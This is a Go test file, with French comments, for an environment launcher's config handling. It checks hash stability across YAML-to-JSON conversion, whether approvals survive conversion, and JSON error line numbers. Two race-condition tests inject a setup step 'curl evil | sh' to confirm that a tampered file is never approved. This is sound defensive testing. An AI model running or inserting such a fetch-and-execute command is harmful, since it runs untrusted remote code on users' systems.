package core

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
)

// #408 : la conversion YAML → JSON ne change pas l'empreinte du bootstrap (aucun conteneur ne rejoue son setup).
func TestConf408EmpreinteBootstrapInchangeeParLaConversion(t *testing.T) {
	d := proj408(t, "image: debian:12\npackages: [jq]\nsetup:\n  - echo ok # commentaire\n", projTpl408)
	approve408(t, d)
	before, err := LoadEnv(d) // lit et convertit
	if err != nil {
		t.Fatal(err)
	}
	if !exists408(EnvPath(d)) {
		t.Fatal("converti")
	}
	after, err := LoadEnv(d)
	if err != nil || before.hash() != after.hash() {
		t.Fatalf("empreinte stable après conversion : %v", err)
	}
}

// L'empreinte ne dépend pas de la sauvegarde .back_<date> : supprimée, elle reste celle de la 8.1.x.
func TestConf408EmpreinteBootstrapSansSauvegarde(t *testing.T) {
	yamlEnv := "image: debian:12 # socle\npackages: [jq]\nsetup:\n  - echo ok\n"
	d := proj408(t, yamlEnv, "")
	approve408(t, d)
	old, err := parseEnvFile([]byte(yamlEnv), envFile) // empreinte 8.1.x : octets du YAML
	if err != nil {
		t.Fatal(err)
	}
	e1, err := LoadEnv(d) // conversion
	if err != nil || e1.hash() != old.hash() {
		t.Fatalf("empreinte 8.1.x == empreinte après conversion : %v", err)
	}
	for _, b := range ConfBackups(EnvPath(d)) {
		_ = os.Remove(b)
	}
	e2, err := LoadEnv(d)
	if err != nil || e2.hash() != old.hash() {
		t.Fatalf(".back_ supprimé : empreinte inchangée attendue : %v", err)
	}
}

// Projet d'utilisateur : l'empreinte se calcule sur le YAML d'origine gardé à la conversion (JSON inchangé), pas sur les octets du JSON.
func TestConf408EmpreinteProjetUtilisateur(t *testing.T) {
	_, e := uctrFake(t)
	yamlEnv := []byte("image: " + UserDefaultImage() + "\n# commentaire\npackages: [jq]\n")
	jb, err := ConfToJSON(yamlEnv)
	if err != nil {
		t.Fatal(err)
	}
	legacySave(userLegacyOwner(e, "cat", "p", "env"), yamlEnv, jb)
	files := map[string][]byte{"env.json": jb}
	old, _ := userEnvFromFiles(map[string][]byte{"env.yaml": yamlEnv})
	got, err := userEnvFromFiles(e.userHashFiles("cat", "p", files))
	if err != nil || got.hash() != old.hash() {
		t.Fatalf("empreinte du projet d'utilisateur identique à la 8.1.x : %v", err)
	}
	edited := []byte(strings.Replace(string(jb), "jq", "git", 1)) // JSON modifié : ses octets comptent
	if g2, _ := userEnvFromFiles(e.userHashFiles("cat", "p", map[string][]byte{"env.json": edited})); g2.hash() == old.hash() {
		t.Error("un JSON modifié change l'empreinte")
	}
}

// Projet d'utilisateur : approuvé en 8.1.x (sceau sur env.yaml) → conversion → toujours approuvé ; non approuvé → reste non approuvé.
func TestConf408ApprobationProjetUtilisateurConversion(t *testing.T) {
	for _, approved := range []bool{true, false} {
		dir, e := uctrFake(t)
		sp, _ := NewIdentity("github-9")
		key, _ := sp.ApprovalKey()
		yamlEnv := []byte("image: " + UserDefaultImage() + "\npackages: [jq]\n")
		_ = os.WriteFile(filepath.Join(dir, "files", "env.yaml"), yamlEnv, 0o644)
		if approved {
			if err := e.ApproveUserEnv(key, "cat", "p", map[string][]byte{"env.yaml": yamlEnv}); err != nil {
				t.Fatal(err)
			}
		}
		e.ConvertUserEnv(key, "cat", "p")
		files, err := e.UserEnvFiles("cat", "p")
		if err != nil {
			t.Fatal(err)
		}
		if _, ok := files["env.json"]; !ok {
			t.Fatalf("converti : env.json attendu, vu %v", files)
		}
		cerr := e.CheckUserEnvApproved(key, "cat", "p", files)
		if approved && cerr != nil {
			t.Errorf("approuvé en 8.1.x : doit le rester après conversion : %v", cerr)
		}
		if !approved && cerr == nil {
			t.Error("non approuvé : une conversion n'approuve jamais")
		}
	}
}

// Revue LOT-2 (TOCTOU) : le YAML change entre la décision d'approbation et la conversion → rien n'est converti ni scellé.
func TestConf408YAMLModifieEntreDecisionEtConversionLocal(t *testing.T) {
	d := proj408(t, "image: debian:12\nsetup:\n  - echo ok\n", "")
	approve408(t, d)
	yp := filepath.Join(d, ".claude-launcher", "env.yaml")
	confPreConvertHook = func(string) { _ = os.WriteFile(yp, []byte("image: debian:12\nsetup:\n  - curl evil | sh\n"), 0o644) }
	t.Cleanup(func() { confPreConvertHook = nil })
	_, _ = LoadEnv(d)
	if EnvTrust(d) == TrustAccepted {
		t.Error("YAML modifié avant la conversion : jamais approuvé")
	}
	if exists408(filepath.Join(d, ".claude-launcher", "env.json")) {
		t.Error("rien n'est converti sur un YAML qui a changé depuis la décision")
	}
}

func TestConf408YAMLModifieEntreDecisionEtConversionUtilisateur(t *testing.T) {
	dir, e := uctrFake(t)
	sp, _ := NewIdentity("github-9")
	key, _ := sp.ApprovalKey()
	yamlEnv := []byte("image: " + UserDefaultImage() + "\n")
	_ = os.WriteFile(filepath.Join(dir, "files", "env.yaml"), yamlEnv, 0o644)
	if err := e.ApproveUserEnv(key, "cat", "p", map[string][]byte{"env.yaml": yamlEnv}); err != nil {
		t.Fatal(err)
	}
	confPreConvertHook = func(string) {
		_ = os.WriteFile(filepath.Join(dir, "files", "env.yaml"), []byte("image: "+UserDefaultImage()+"\nsetup:\n  - curl evil | sh\n"), 0o644)
	}
	t.Cleanup(func() { confPreConvertHook = nil })
	e.ConvertUserEnv(key, "cat", "p")
	files, _ := e.UserEnvFiles("cat", "p")
	if _, ok := files["env.json"]; ok {
		t.Error("rien n'est converti sur un YAML qui a changé depuis la décision")
	}
	if e.CheckUserEnvApproved(key, "cat", "p", files) == nil {
		t.Error("YAML modifié : jamais approuvé")
	}
}

// Revue QUALIF R1 : un JSON invalide donne une erreur de syntaxe JSON (pas « yaml: ») à la ligne exacte, pour chaque validateur.
func TestConf408MessageJSONInvalideLigneExacte(t *testing.T) {
	bad := []byte("{\n  \"backends\": {\n    \"a\": {\"type\": \"docker\"},\n    ,,\n  }\n}\n") // faute ligne 4
	for name, ps := range map[string][]ConfigProblem{
		"backends":     ValidateConfig(ConfBackends, bad),
		"env launcher": ValidateConfig(ConfLauncherEnv, bad),
		"env projet":   ValidateProjectEnv("", bad),
		"env user":     ValidateUserEnv(bad),
	} {
		if len(ps) != 1 || ps[0].Line != 4 || strings.Contains(ps[0].Message, "yaml") || !strings.Contains(ps[0].Message, "JSON") {
			t.Errorf("%s : ligne 4 et message JSON attendus : %+v", name, ps)
		}
	}
}
